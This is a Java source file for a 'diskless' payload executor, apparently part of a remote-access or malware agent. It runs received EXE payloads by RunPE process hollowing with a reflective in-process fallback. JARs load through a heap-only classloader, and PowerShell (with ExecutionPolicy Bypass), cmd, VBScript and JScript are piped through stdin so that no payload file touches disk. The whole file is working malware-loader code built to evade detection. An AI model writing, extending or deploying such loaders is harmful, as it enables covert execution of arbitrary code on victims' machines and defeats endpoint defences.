package dev.jbootstrap.payload.mem;

import java.io.ByteArrayInputStream;
import java.io.InputStream;
import java.net.URL;
import java.net.URLClassLoader;
import java.nio.charset.StandardCharsets;
import java.util.Locale;
import java.util.concurrent.TimeUnit;
import java.util.jar.JarEntry;
import java.util.jar.JarInputStream;

import dev.jbootstrap.payload.api.DevLog;

/**
 * In-memory execution — payload bytes never touch the client disk.
 * <ul>
 *   <li>EXE → RunPE (remote VirtualAllocEx) → Reflective (local VirtualAlloc)</li>
 *   <li>JAR → heap ClassLoader</li>
 *   <li>scripts → stdin pipes (no temp .ps1/.bat)</li>
 * </ul>
 * Ghosting / memexec.dll paths that write temp files are intentionally unused.
 */
public final class MemoryExec {

    private static final int MAX_BYTES = 64 * 1024 * 1024;

    private MemoryExec() {}

    public record Result(boolean ok, Integer exitCode, Integer pid, String message, boolean waited) {}

    public static Result run(byte[] data, String fileName, boolean wait) {
        if (data == null || data.length == 0) {
            return new Result(false, null, null, "empty payload", wait);
        }
        if (data.length > MAX_BYTES) {
            return new Result(false, null, null, "payload exceeds 64 MiB limit", wait);
        }
        String name = fileName == null ? "payload.bin" : fileName.trim();
        String ext = extension(name);

        return switch (ext) {
            case "exe", "com" -> runNativePe(data, name, wait);
            case "jar" -> runJar(data, name, wait);
            case "ps1" -> runPowerShell(data, wait);
            case "bat", "cmd" -> runCmdScript(data, wait);
            case "vbs" -> runCscript(data, "vbs", wait);
            case "js", "jse" -> runCscript(data, "js", wait);
            default -> new Result(
                    false,
                    null,
                    null,
                    "unsupported in-memory type ." + ext + " (use exe/jar/ps1/bat/cmd/vbs/js)",
                    wait);
        };
    }

    private static Result runNativePe(byte[] data, String name, boolean wait) {
        DevLog.info("fs", "diskless PE load: " + name + " (" + data.length + " B)");

        // 1) RunPE — map into suspended host process memory (no payload file on disk).
        //    Preferred for EXE: separate process, agent JVM stays alive.
        PeMemoryLoader.Result remote = PeMemoryLoader.loadAndRun(data, name);
        if (remote.ok()) {
            if (!wait || remote.pid() == null) {
                return new Result(true, null, remote.pid(), remote.message() + " [diskless-RunPE]", false);
            }
            return waitForPid(remote.pid(), remote.message() + " [diskless-RunPE]");
        }
        DevLog.info("fs", "RunPE failed → reflective in-process (" + remote.message() + ")");

        // 2) Reflective — VirtualAlloc in current JVM (heap/native mem only, no disk).
        ReflectivePeLoader.Result refl = ReflectivePeLoader.loadAndExecute(data, name, wait);
        if (refl.ok()) {
            return new Result(true, null, refl.tid(), refl.message() + " [diskless-reflect]", wait);
        }

        return new Result(false, null, null,
                "diskless load failed | RunPE: " + remote.message()
                        + " | reflective: " + refl.message(),
                wait);
    }

    private static Result runJar(byte[] data, String name, boolean wait) {
        try {
            String mainClass = findJarMainClass(data);
            if (mainClass == null || mainClass.isBlank()) {
                return new Result(false, null, null, "JAR has no Main-Class manifest", wait);
            }
            InMemoryJarClassLoader loader = new InMemoryJarClassLoader(data);
            Class<?> main = Class.forName(mainClass, true, loader);
            var method = main.getMethod("main", String[].class);
            if (!wait) {
                Thread t = new Thread(() -> {
                    try {
                        method.invoke(null, (Object) new String[0]);
                    } catch (Exception ignored) {
                        /* fire-and-forget */
                    }
                }, "mem-jar-" + name);
                t.setDaemon(true);
                t.start();
                return new Result(true, null, null, "started JAR in-memory: " + mainClass, false);
            }
            method.invoke(null, (Object) new String[0]);
            return new Result(true, 0, null, "JAR finished: " + mainClass, true);
        } catch (Exception e) {
            return new Result(false, null, null, "JAR exec failed: " + e.getMessage(), wait);
        }
    }

    private static Result runPowerShell(byte[] data, boolean wait) {
        String script = new String(data, StandardCharsets.UTF_8);
        ProcessBuilder pb = new ProcessBuilder(
                "powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", "-");
        pb.redirectErrorStream(true);
        if (!wait) {
            pb.redirectOutput(ProcessBuilder.Redirect.DISCARD);
        }
        try {
            Process p = pb.start();
            p.getOutputStream().write(script.getBytes(StandardCharsets.UTF_8));
            p.getOutputStream().close();
            if (!wait) {
                return new Result(true, null, (int) p.pid(), "started PowerShell in-memory", false);
            }
            boolean finished = p.waitFor(120, TimeUnit.SECONDS);
            if (!finished) {
                p.destroyForcibly();
                return new Result(false, null, null, "PowerShell timeout after 120s", true);
            }
            return new Result(p.exitValue() == 0, p.exitValue(), null, "PowerShell exit " + p.exitValue(), true);
        } catch (Exception e) {
            return new Result(false, null, null, "PowerShell failed: " + e.getMessage(), wait);
        }
    }

    private static Result runCmdScript(byte[] data, boolean wait) {
        ProcessBuilder pb = new ProcessBuilder("cmd.exe", "/Q", "/C", "-");
        pb.redirectErrorStream(true);
        if (!wait) {
            pb.redirectOutput(ProcessBuilder.Redirect.DISCARD);
        }
        try {
            Process p = pb.start();
            p.getOutputStream().write(data);
            p.getOutputStream().close();
            if (!wait) {
                return new Result(true, null, (int) p.pid(), "started CMD script in-memory", false);
            }
            boolean finished = p.waitFor(120, TimeUnit.SECONDS);
            if (!finished) {
                p.destroyForcibly();
                return new Result(false, null, null, "CMD timeout after 120s", true);
            }
            return new Result(p.exitValue() == 0, p.exitValue(), null, "CMD exit " + p.exitValue(), true);
        } catch (Exception e) {
            return new Result(false, null, null, "CMD failed: " + e.getMessage(), wait);
        }
    }

    private static Result runCscript(byte[] data, String ext, boolean wait) {
        ProcessBuilder pb = new ProcessBuilder("cscript.exe", "//Nologo", "//E:" + ext, "-");
        pb.redirectErrorStream(true);
        if (!wait) {
            pb.redirectOutput(ProcessBuilder.Redirect.DISCARD);
        }
        try {
            Process p = pb.start();
            p.getOutputStream().write(data);
            p.getOutputStream().close();
            if (!wait) {
                return new Result(true, null, (int) p.pid(), "started cscript in-memory", false);
            }
            boolean finished = p.waitFor(120, TimeUnit.SECONDS);
            if (!finished) {
                p.destroyForcibly();
                return new Result(false, null, null, "cscript timeout after 120s", true);
            }
            return new Result(p.exitValue() == 0, p.exitValue(), null, "cscript exit " + p.exitValue(), true);
        } catch (Exception e) {
            return new Result(false, null, null, "cscript failed: " + e.getMessage(), wait);
        }
    }

    private static Result waitForPid(int pid, String prefix) {
        long deadline = System.nanoTime() + TimeUnit.SECONDS.toNanos(120);
        while (System.nanoTime() < deadline) {
            if (!ProcessHandle.of(pid).map(ProcessHandle::isAlive).orElse(false)) {
                return new Result(true, null, pid, prefix + " (process exited)", true);
            }
            try {
                Thread.sleep(250);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                return new Result(false, null, pid, "interrupted while waiting", true);
            }
        }
        return new Result(true, null, pid, prefix + " (still running after 120s)", true);
    }

    private static String extension(String name) {
        int dot = name.lastIndexOf('.');
        if (dot < 0 || dot >= name.length() - 1) {
            return "";
        }
        return name.substring(dot + 1).toLowerCase(Locale.ROOT);
    }

    private static String findJarMainClass(byte[] jarBytes) throws Exception {
        try (JarInputStream jis = new JarInputStream(new ByteArrayInputStream(jarBytes))) {
            var attrs = jis.getManifest() == null ? null : jis.getManifest().getMainAttributes();
            if (attrs != null) {
                String main = attrs.getValue("Main-Class");
                if (main != null && !main.isBlank()) {
                    return main.trim();
                }
            }
        }
        return null;
    }

    private static final class InMemoryJarClassLoader extends URLClassLoader {
        private final byte[] jarBytes;

        InMemoryJarClassLoader(byte[] jarBytes) {
            super(new URL[0], ClassLoader.getSystemClassLoader());
            this.jarBytes = jarBytes;
        }

        @Override
        protected Class<?> findClass(String name) throws ClassNotFoundException {
            String path = name.replace('.', '/').concat(".class");
            try (JarInputStream jis = new JarInputStream(new ByteArrayInputStream(jarBytes))) {
                JarEntry entry;
                while ((entry = jis.getNextJarEntry()) != null) {
                    if (entry.getName().equals(path)) {
                        byte[] bytes = jis.readAllBytes();
                        return defineClass(name, bytes, 0, bytes.length);
                    }
                }
            } catch (Exception e) {
                throw new ClassNotFoundException(name, e);
            }
            throw new ClassNotFoundException(name);
        }

        @Override
        public InputStream getResourceAsStream(String name) {
            try (JarInputStream jis = new JarInputStream(new ByteArrayInputStream(jarBytes))) {
                JarEntry entry;
                while ((entry = jis.getNextJarEntry()) != null) {
                    if (entry.getName().equals(name)) {
                        return new ByteArrayInputStream(jis.readAllBytes());
                    }
                }
            } catch (Exception ignored) {
                /* fall through */
            }
            return super.getResourceAsStream(name);
        }
    }
}
